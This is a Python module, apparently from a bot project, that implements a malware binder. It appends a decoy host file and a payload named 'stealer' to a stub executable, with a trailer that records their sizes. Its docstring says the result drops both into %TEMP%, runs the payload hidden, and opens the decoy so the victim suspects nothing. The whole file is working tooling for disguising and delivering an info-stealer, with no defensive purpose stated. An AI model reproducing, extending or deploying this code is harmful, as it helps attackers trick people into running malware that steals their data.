from __future__ import annotations

import struct
from pathlib import Path

from bot.config import Settings

MAGIC = b"OLLBND1\x00"
TAIL = 8 + 8 + 8 + 4  # magic, payloadLen, userLen, nameLen


class BinderError(RuntimeError):
    pass


def bind(settings: Settings, host_file: bytes, host_name: str, stealer: Path, output: Path) -> Path:
    """Produces stub + host blob + payload blob + trailer.

    The stub extracts both blobs to %TEMP%, launches the payload hidden, then
    opens the host file so the user sees what they clicked.
    """
    stub = settings.stub_exe
    if not stub.exists():
        raise BinderError(f"stub.exe not found: {stub}")
    if not stealer.exists():
        raise BinderError(f"payload not found: {stealer}")

    stub_bytes = stub.read_bytes()
    if stub_bytes.endswith(MAGIC):
        raise BinderError("stub already contains a payload")

    payload = stealer.read_bytes()
    name = host_name.encode("utf-8")

    output.parent.mkdir(parents=True, exist_ok=True)
    with output.open("wb") as handle:
        handle.write(stub_bytes)
        handle.write(host_file)
        handle.write(payload)
        handle.write(name)
        handle.write(struct.pack("<I", len(name)))
        handle.write(struct.pack("<Q", len(host_file)))
        handle.write(struct.pack("<Q", len(payload)))
        handle.write(MAGIC)

    return output


def inspect(path: Path) -> dict[str, int | str]:
    data = path.read_bytes()
    if not data.endswith(MAGIC) or len(data) < TAIL:
        return {}
    user_len, payload_len = struct.unpack("<QQ", data[-24:-8])
    (name_len,) = struct.unpack("<I", data[-28:-24])
    name_end = len(data) - TAIL
    name = data[name_end - name_len : name_end].decode("utf-8", "replace")
    return {"host": name, "host_bytes": user_len, "payload_bytes": payload_len}
